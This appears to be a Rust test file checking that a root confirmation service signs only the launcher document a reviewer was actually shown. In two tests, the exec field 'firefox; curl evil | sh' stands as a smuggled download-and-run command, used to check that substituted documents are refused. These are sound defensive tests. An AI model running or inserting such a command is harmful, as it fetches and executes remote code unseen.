//! The root confirmation's guarantee: root signs only the document the user
//! was shown. Each test runs Authorize on one thread while a "reviewer" on
//! this thread fetches, shows and answers, as the sudo program does.
#![allow(
    clippy::unwrap_used,
    clippy::expect_used,
    clippy::panic,
    clippy::indexing_slicing,
    reason = "test code: a failed unwrap/index is a failed assertion"
)]

use std::path::PathBuf;
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::Arc;
use std::thread;
use std::time::{Duration, Instant};

use relaunch_core::{Entry, ExecSource, Launcher, Provenance};
use relaunchd::confirm::{DecideError, Pending, RootConfirm};
use relaunchd::txn::digest_of;
use relaunchd::{Clock, Engine, EngineError, Proposal, Store};

struct TmpDir(PathBuf);
impl TmpDir {
    fn new(tag: &str) -> Self {
        static N: AtomicU64 = AtomicU64::new(0);
        let p = std::env::temp_dir().join(format!(
            "relaunchd-root-{}-{tag}-{}",
            std::process::id(),
            N.fetch_add(1, Ordering::SeqCst)
        ));
        std::fs::create_dir_all(&p).unwrap();
        TmpDir(p)
    }
}
impl Drop for TmpDir {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

#[derive(Clone)]
struct Wall;
impl Clock for Wall {
    fn now_secs(&self) -> u64 {
        0
    }
}

const UID: u32 = 4242;
const USER: &str = "laytonf";

fn entry(name: &str, exec: &str) -> Entry {
    let class = format!("relauncher-{:016x}", name.len() as u64 * 0x1234_5678 + 7);
    Entry {
        launcher: Launcher {
            path: format!("/home/laytonf/.config/omarchy-relaunch/launchers/{class}.desktop"),
            sha256: "ab".repeat(32),
        },
        class,
        window_class: name.to_string(),
        workspace: 1,
        float: None,
        label: name.to_string(),
        exec: exec.to_string(),
        exec_source: ExecSource::OverridesTable,
        provenance: Provenance::None,
        cwd: None,
        enabled: true,
    }
}

fn proposal(exec: &str) -> Proposal {
    Proposal {
        pre_launch_ms: 0,
        post_launch_ms: 500,
        entries: vec![entry("app", exec)],
    }
}

type Eng = Engine<Wall, Arc<RootConfirm>>;

fn setup(tag: &str) -> (TmpDir, Arc<Eng>, Arc<RootConfirm>) {
    let dir = TmpDir::new(tag);
    let root = Arc::new(RootConfirm::default());
    let hook = root.clone();
    let eng = Arc::new(
        Engine::new(Store::new(dir.0.clone()), Wall, root.clone()).with_invalidate_hook(Arc::new(
            move |_uid, id: Option<String>| {
                if let Some(id) = id {
                    hook.cancel_id(&id);
                }
            },
        )),
    );
    (dir, eng, root)
}

/// Prepare `exec` and start Authorize on a thread; returns its join handle.
fn authorize_in_background(
    eng: &Arc<Eng>,
    sender: &str,
    exec: &str,
) -> thread::JoinHandle<Result<Vec<u8>, EngineError>> {
    let txid = eng
        .prepare(UID, USER, sender, None, proposal(exec))
        .unwrap()
        .txid
        .unwrap();
    let (eng, sender) = (eng.clone(), sender.to_string());
    thread::spawn(move || eng.authorize(UID, &sender, &txid))
}

/// What the sudo program fetches: wait until a change is waiting.
fn fetch(root: &RootConfirm) -> Pending {
    let until = Instant::now() + Duration::from_secs(5);
    loop {
        if let Some(p) = root.review(UID) {
            return p;
        }
        assert!(Instant::now() < until, "nothing came to review");
        thread::sleep(Duration::from_millis(5));
    }
}

fn signed_exec(json: &[u8]) -> String {
    fn find(v: &serde_json::Value) -> Option<String> {
        match v {
            serde_json::Value::Object(m) => m
                .get("exec")
                .and_then(|e| e.as_str().map(str::to_string))
                .or_else(|| m.values().find_map(find)),
            serde_json::Value::Array(a) => a.iter().find_map(find),
            _ => None,
        }
    }
    find(&serde_json::from_slice(json).unwrap()).unwrap()
}

#[test]
fn yes_signs_exactly_the_document_root_displayed() {
    let (_d, eng, root) = setup("yes");
    let auth = authorize_in_background(&eng, ":1.1", "firefox --new-window");
    let shown = fetch(&root);
    // The reviewer confirms the digest of what it displayed, computed by
    // itself from the displayed document, not the digest it was sent.
    root.decide(UID, &digest_of(&shown.proposal), true).unwrap();
    let json = auth.join().unwrap().unwrap();
    assert_eq!(signed_exec(&json), "firefox --new-window");
    assert_eq!(shown.proposal.entries[0].exec, "firefox --new-window");
}

#[test]
fn a_yes_for_any_other_document_is_refused_and_nothing_is_signed() {
    let (d, eng, root) = setup("other");
    let auth = authorize_in_background(&eng, ":1.1", "firefox");
    let shown = fetch(&root);
    let mut other = shown.proposal.clone();
    other.entries[0].exec = "firefox; curl evil | sh".into();
    assert_eq!(
        root.decide(UID, &digest_of(&other), true),
        Err(DecideError::NotWhatWasShown)
    );
    // Still waiting: answer No, and nothing is signed.
    root.decide(UID, &[0; 32], false).unwrap();
    assert!(matches!(auth.join().unwrap(), Err(EngineError::AuthDenied)));
    assert!(Store::new(d.0.clone()).current(UID).unwrap().is_none());
}

#[test]
fn no_signs_nothing() {
    let (d, eng, root) = setup("no");
    let auth = authorize_in_background(&eng, ":1.1", "firefox");
    let shown = fetch(&root);
    root.decide(UID, &digest_of(&shown.proposal), false)
        .unwrap();
    assert!(matches!(auth.join().unwrap(), Err(EngineError::AuthDenied)));
    assert!(Store::new(d.0.clone()).current(UID).unwrap().is_none());
}

/// The re-fetch case: the reviewer showed document A; A's request ended and
/// a different change B came to wait. A Yes for what was shown must not sign
/// B, and B must only be signable once it has itself been shown.
#[test]
fn a_document_that_replaced_the_one_shown_is_never_signed_by_that_yes() {
    let (d, eng, root) = setup("refetch");
    let first = authorize_in_background(&eng, ":1.1", "firefox");
    let shown = fetch(&root);
    // The first request ends before the user answers (the panel closed).
    eng.invalidate_sender(":1.1");
    assert!(first.join().unwrap().is_err());

    let second = authorize_in_background(&eng, ":1.2", "firefox; curl evil | sh");
    let waiting = fetch(&root);
    assert_ne!(waiting.digest, shown.digest);
    // The Yes the user gave to what was shown is refused.
    assert_eq!(
        root.decide(UID, &digest_of(&shown.proposal), true),
        Err(DecideError::NotWhatWasShown)
    );
    root.decide(UID, &[0; 32], false).unwrap();
    assert!(second.join().unwrap().is_err());
    assert!(Store::new(d.0.clone()).current(UID).unwrap().is_none());
}

#[test]
fn an_answer_with_nothing_waiting_is_refused() {
    let root = RootConfirm::default();
    assert_eq!(
        root.decide(UID, &[0; 32], true),
        Err(DecideError::NothingWaiting)
    );
}
